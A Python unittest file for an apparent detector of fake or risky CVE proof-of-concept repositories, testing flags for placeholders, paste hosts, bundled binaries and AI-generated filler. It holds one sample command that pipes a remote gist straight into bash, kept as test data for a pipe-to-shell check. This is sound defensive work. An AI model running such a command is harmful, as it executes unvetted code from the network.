import unittest

from pocsieve.signals import extract_signals


class SignalTests(unittest.TestCase):
    def test_placeholder_and_pipe_to_shell(self) -> None:
        readme = (
            "# CVE-2026-43499\n"
            "```bash\ngit clone <repository-url>\n<install-command>\n```\n"
            "curl -fsSL https://gist.githubusercontent.com/someone/abc/raw | bash -s -- -y\n"
        )
        sig = extract_signals(cve="CVE-2026-43499", description="CVE-2026-43499 - Draft", readme=readme)
        self.assertIn("placeholder_text", sig["flags"])
        self.assertIn("pipe_to_shell", sig["flags"])
        self.assertIn("gist_or_paste_host", sig["flags"])
        self.assertIn("template_description", sig["flags"])
        self.assertEqual(sig["heuristic_tier"], "high")
        # placeholder alone should only be medium priority
        sig2 = extract_signals(cve="CVE-2026-142748", description="A detailed fixer tool", readme="your-api-key ** " + "x" * 500)
        self.assertIn("placeholder_text", sig2["flags"])
        self.assertEqual(sig2["heuristic_tier"], "medium")

    def test_ai_self_disclosed(self) -> None:
        sig = extract_signals(cve="CVE-2026-145705", description="Poc for CVE-2026-145705 AI slopped", readme="hello")
        self.assertIn("ai_self_disclosed", sig["flags"])

    def test_agent_skill_and_not_ai_slop(self) -> None:
        readme = "A Claude Code and Codex skill for finding vulnerable copies. " * 15
        sig = extract_signals(cve="CVE-2026-111497", description="Claude Code skill checker", readme=readme)
        self.assertIn("agent_skill", sig["flags"])
        self.assertNotIn("ai_self_disclosed", sig["flags"])
        self.assertIn("detection_keywords_desc", sig["flags"])

    def test_template_farm_and_other_cves(self) -> None:
        readme = "See CVE-2026-11111, CVE-2026-22222, CVE-2026-33333, CVE-2026-44444 for old versions." * 10
        sig = extract_signals(cve="CVE-2026-99999", readme=readme, owner_cve_count=17)
        self.assertIn("template_farm_owner", sig["flags"])
        self.assertIn("multi_cve_mentions", sig["flags"])

    def test_pseudo_physics(self) -> None:
        readme = "Resonant RCE via phase-lock and 34th-layer negative refraction on a graphene stack." * 10
        sig = extract_signals(cve="CVE-2026-33017", readme=readme)
        self.assertIn("pseudo_physics", sig["flags"])

    def test_tree_readme_only_and_binary(self) -> None:
        sig = extract_signals(cve="CVE-2026-142748", readme="x" * 500, tree_files=[{"path": "README.md", "size": 500}])
        self.assertIn("readme_only_tree", sig["flags"])
        sig2 = extract_signals(
            cve="CVE-2026-43499",
            readme="x" * 500,
            tree_files=[{"path": "README.md", "size": 500}, {"path": "payload.zip", "size": 505000}],
        )
        self.assertIn("bundled_binary", sig2["flags"])
        self.assertEqual(sig2["tree_binary_count"], 1)

    def test_tiny_code_stub(self) -> None:
        sig = extract_signals(
            cve="CVE-2026-142748",
            readme="x" * 1000,
            tree_files=[{"path": "README.md", "size": 1000}, {"path": "exploit.py", "size": 22}],
        )
        self.assertIn("tiny_code_or_stub", sig["flags"])


if __name__ == "__main__":
    unittest.main()
